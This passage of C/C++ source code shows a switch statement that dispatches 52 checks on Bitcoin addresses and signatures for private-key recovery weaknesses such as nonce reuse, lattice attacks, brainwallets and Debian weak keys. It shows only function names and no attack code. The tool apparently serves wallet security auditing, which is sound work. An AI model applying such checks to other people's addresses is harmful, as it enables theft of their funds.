            if (result_cb) result_cb(res);
            continue;
        }

        // Run the check
        switch (cd.id) {
            case  1: res = check_phantom_sig(sigs); break;
            case  2: res = check_deserialize_sig(sigs); break;
            case  3: res = check_sighash_single_bug(sigs); break;
            case  4: res = check_low_s(sigs); break;
            case  5: res = check_weak_r(sigs); break;
            case  6: res = check_nonce_reuse(sigs); break;
            case  7: res = check_android_securerandom(sigs); break;
            case  8: res = check_duplicate_z_cross(sigs); break;
            case  9: res = check_range_nonce_kz(address, sigs); break;
            case 10: res = check_k_equals_d(address, sigs); break;
            case 11: res = check_range_nonce_kzp(address, sigs); break;
            case 12: res = check_k_xor_z(address, sigs); break;
            case 13: res = check_k_plus_d(address, sigs); break;
            case 14: res = check_k_mul_d(address, sigs); break;
            case 15: res = check_bip32_parent_leak(address); break;
            case 16: res = check_mini_private_key(address); break;
            case 17: res = check_brainwallet_sha256(address); break;
            case 18: res = check_brainwallet_sha256x2(address); break;
            case 19: res = check_k_sequential(address, sigs); break;
            case 20: res = check_warpwallet(address); break;
            case 21: res = check_k_timestamp(address, sigs); break;
            case 22: res = check_crosschain_eth(address, sigs); break;
            case 23: res = check_weak_r_lattice(address, sigs); break;
            case 24: res = check_k_from_lcg(address, sigs); break;
            case 25: res = check_jacobian_coord(address, sigs); break;
            case 26: res = check_k_from_mt(address, sigs); break;
            case 27: res = check_partial_nonce_lattice(address, sigs); break;
            case 28: res = check_weak_r_bsgs(address, sigs); break;
            case 29: res = check_k_equals_neg_z(address, sigs); break;
            case 30: res = check_k_equals_neg_d(address, sigs); break;
            case 31: res = check_r_equals_s(sigs); break;
            case 32: res = check_k_from_r(address, sigs); break;
            case 33: res = check_s_equals_r_inv(sigs); break;
            case 34: res = check_brainwallet_sha1(address); break;
            case 35: res = check_brainwallet_md5(address); break;
            case 36: res = check_brainwallet_hmac(address); break;
            case 37: res = check_brainwallet_electrum(address); break;
            case 38: res = check_k_from_xorshift(address, sigs); break;
            case 39: res = check_privkey_small(address, sigs); break;
            case 40: res = check_debian_weak_key(address, sigs); break;
            case 41: res = check_same_k_diff_hashtype(address, sigs); break;
            case 42: res = check_schnorr_nonce_reuse(address, sigs); break;
            case 43: res = check_padding_oracle(sigs); break;
            case 44: res = check_gauss_jacobi(address, sigs); break;
            case 45: res = check_btc_recover(address); break;
            case 46: res = check_pohlig_hellman(address, sigs); break;
            case 47: res = check_whitebox(sigs); break;
            case 48: res = check_fault_injection(sigs); break;
            case 49: res = check_scalar_timing(sigs); break;
            case 50: res = check_quantum_estimate(sigs); break;
            case 51: res = check_vector76(sigs); break;
            case 52: res = check_dust_tracking(address, sigs); break;
            default:
                res = make_stub(cd.id, cd.key, cd.name, true);
                res.note = "SKIP_NOT_IMPL";
                break;
        }

        if (result_cb) result_cb(res);
    }
}
